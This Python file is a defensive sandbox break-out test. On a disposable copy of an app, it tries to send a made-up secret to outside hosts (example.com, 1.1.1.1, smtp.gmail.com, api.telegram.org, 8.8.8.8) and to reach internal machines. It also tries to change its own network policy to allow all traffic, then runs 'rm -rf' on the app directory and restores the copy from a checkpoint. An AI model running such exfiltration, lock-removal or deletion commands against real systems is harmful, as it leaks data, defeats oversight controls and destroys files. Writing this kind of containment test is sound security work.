"""The break-out test. A copy of an app is made on a computer of its own, and hostile code runs in the copy.

It tries to send a made-up secret out, to reach the family's other computers and to change its own lock. Then it deletes
every file it can, and the copy is put back from a checkpoint and thrown away. The real app is only read.
Every attempt is an ordinary connection or a documented command, made from a computer this family owns."""
import json
import time

PREFIX = "hm-x-check-brk-"  # the nightly job clears anything left with this name
SECRET = "Bank card PIN 4821"  # made up, and written only into the copy

# Runs inside the copy. A way out counts as blocked only on an answer that the lock gives, never on "I am not sure".
PROBE = r'''
import json, re, socket, ssl, struct, subprocess, sys, time
SECRET, PLACES = sys.argv[1], json.loads(sys.argv[2])
def name(host, port):
    try:
        ip = socket.getaddrinfo(host, port, type=socket.SOCK_STREAM)[0][4]
    except socket.gaierror as e:
        return (True if e.errno == socket.EAI_AGAIN else None), e.strerror or str(e)
    try:
        socket.create_connection(ip[:2], 4).close()
        return False, "connected to " + host
    except OSError as e:
        return True, str(e)
def ask(ip, port, host, lock=False):
    body = SECRET.encode()
    try:
        s = socket.create_connection((ip, port), 4)
        s.settimeout(4)
        if lock:
            c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
            s = c.wrap_socket(s, server_hostname=host)
        s.sendall(b"POST / HTTP/1.1\r\nHost: " + host.encode() + b"\r\nContent-Length: %d\r\nConnection: close\r\n\r\n" % len(body) + body)
        head = s.recv(2000).decode("latin-1")
    except ssl.SSLError:
        return True, "Connection cut before anything was sent"
    except socket.timeout:
        return None, "no answer"
    except OSError as e:
        return True, e.strerror or str(e)
    if not head:
        return True, "Connection cut, no answer"
    m = re.search(r"x-sprite-egress-error:\s*([^\r\n]+)", head, re.I)
    return bool(m), head.split("\r\n")[0][9:60] + (", " + m.group(1) if m else "")
def book():
    q = struct.pack(">HHHHHH", 7, 256, 1, 0, 0, 0) + b"\x07example\x03com\x00" + struct.pack(">HH", 1, 1)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(3); s.sendto(q, ("8.8.8.8", 53))
    try:
        r = s.recv(500)
    except socket.timeout:
        return None, "no answer"
    code, found = r[3] & 15, struct.unpack(">H", r[6:8])[0]
    return code == 5 and not found, "Query refused" if code == 5 else "it answered"
def port(ip, n):
    try:
        socket.create_connection((ip, n), 4).close()
        return False, "connected"
    except socket.timeout:
        return None, "no answer"
    except OSError as e:
        return True, e.strerror or str(e)
def cli(*a):
    p = subprocess.run(["sprite-env", "policy", "network", *a], capture_output=True, text=True, timeout=8)
    return p.returncode, p.stdout + p.stderr
def unlock():
    code, said = cli("set", json.dumps({"rules": [{"domain": "*", "action": "allow"}]}))
    m = re.search(r"status=(\d+)", said), re.search(r'"code":"(\w+)"', said)
    return (True if code and m[1] else False if not code else None), " ".join(x.group(1) for x in m if x) or said[:90]
def inside(host):
    def go():
        try:
            s = socket.create_connection((host, 80), 4); s.settimeout(4)
            s.sendall(b"GET /health HTTP/1.1\r\nHost: " + host.encode() + b"\r\nConnection: close\r\n\r\n")
            head = s.recv(300).decode("latin-1")
        except socket.timeout:
            return None, "no answer"
        except OSError as e:
            return True, e.strerror or str(e)
        first = head.split("\r\n")[0]
        return (True if not head or " 403" in first else False), first[9:60] or "Connection cut, no answer"
    return go
WAYS = [("site", lambda: name("example.com", 443)), ("address", lambda: ask("1.1.1.1", 80, "example.com")), ("secret", lambda: ask("1.1.1.1", 443, "one.one.one.one", True)),
        ("mail", lambda: name("smtp.gmail.com", 587)), ("chat", lambda: name("api.telegram.org", 443)), ("file", lambda: port("1.1.1.1", 22)), ("book", book)]
WAYS += [(k, inside(h)) for k, h in PLACES.items()]
WAYS += [("account", lambda: name("api.sprites.dev", 443)), ("unlock", unlock)]
out = []
for key, go in WAYS:
    t = time.time()
    try:
        ok, said = go()
    except Exception as e:
        ok, said = None, type(e).__name__
    out.append({"key": key, "blocked": ok, "said": re.sub(r"\s+", " ", said)[:90], "ms": round((time.time() - t) * 1000)})
print(json.dumps(out))
'''

WORDS = {  # what each attempt is, in the order it is shown
    "site": ("Send the secret to a website", "example.com"), "address": ("Skip the name, use a bare address", "1.1.1.1"), "secret": ("Send it encrypted", "1.1.1.1, port 443"),
    "mail": ("Email it out", "smtp.gmail.com"), "chat": ("Message it to a stranger", "api.telegram.org"), "file": ("Copy it over as a file", "1.1.1.1, port 22"), "book": ("Ask an outside address book", "8.8.8.8"),
    "app": ("Break into another family app", "its private computer"), "papers": ("Open someone else’s papers", "the family records computer"), "elvin": ("Get into Elvin himself", "Elvin’s computer"),
    "account": ("Take over every computer at once", "api.sprites.dev"), "unlock": ("Switch off its own lock", "its network rule")}

COUNT = ("cd /home/sprite/app 2>/dev/null && find . -type f -not -path '*/__pycache__/*' -print0 | sort -z | xargs -0 sha256sum | sha256sum | cut -c1-16; "
         "find /home/sprite/app -type f -not -path '*/__pycache__/*' 2>/dev/null | wc -l")


def files(S, sprite):
    """(a fingerprint of every file in the app, how many there are)"""
    said = S.exec(sprite, COUNT, timeout_ms=30000)["stdout"].split()
    return (said[0] if len(said) > 1 else ""), int(said[-1])


def run(S, app, copy, places, opens, st):
    """Fills st as it goes, for the page that is watching. places: {"app": host, ...}. opens(copy) says whether the copied app answers."""
    if not copy.startswith(PREFIX):
        raise ValueError("this test only ever runs on a copy")
    try:
        real = files(S, app)
        rules = S.get_policy(app)["rules"]
        t = time.time()
        S.fork(app, S.latest_checkpoint(app) or "v1", copy)
        st["copied"] = round(time.time() - t, 1)
        if S.get_policy(copy)["rules"] != rules:  # the copy must be locked exactly as the app is, or the test says nothing
            raise RuntimeError("the copy has a different lock")
        st["open"] = [r["domain"] for r in rules if r.get("action") == "allow"]
        S.exec(copy, argv=["python3", "-c", "import sys;open('/home/sprite/app/data/secret.txt','w').write(sys.argv[1])", SECRET], timeout_ms=30000)
        st["step"] = "attack"
        said = json.loads(S.exec(copy, argv=["python3", "-c", PROBE, SECRET, json.dumps(places)], timeout_ms=90000)["stdout"].strip().splitlines()[-1])
        held = S.get_policy(copy)["rules"] == rules
        for x in said:
            x["try"], x["target"] = WORDS[x["key"]]
            if x["key"] == "unlock" and not held:
                x["blocked"], x["said"] = False, "the rule changed"
        st["ways"], st["step"] = said, "wreck"
        S.checkpoint(copy, "before-wreck", "before the wreck")
        before = files(S, copy)
        st["files"] = before[1]
        S.exec(copy, "rm -rf /home/sprite/app/* /home/sprite/app/.[!.]*", timeout_ms=30000)
        st["left"] = files(S, copy)[1]
        st["step"] = "restore"
        t = time.time()
        S.restore(copy, "before-wreck")
        after = files(S, copy)
        st["restored"], st["back"], st["same"] = round(time.time() - t, 1), after[1], after == before
        for _ in range(8):
            if opens(copy):
                st["opens"] = True
                break
            time.sleep(1)
        st["step"] = "clean"
        st["real_same"] = files(S, app) == real
    finally:
        try:
            S.delete(copy)
            st["deleted"] = True
        except Exception:
            st["deleted"] = False
    st["step"] = "done"
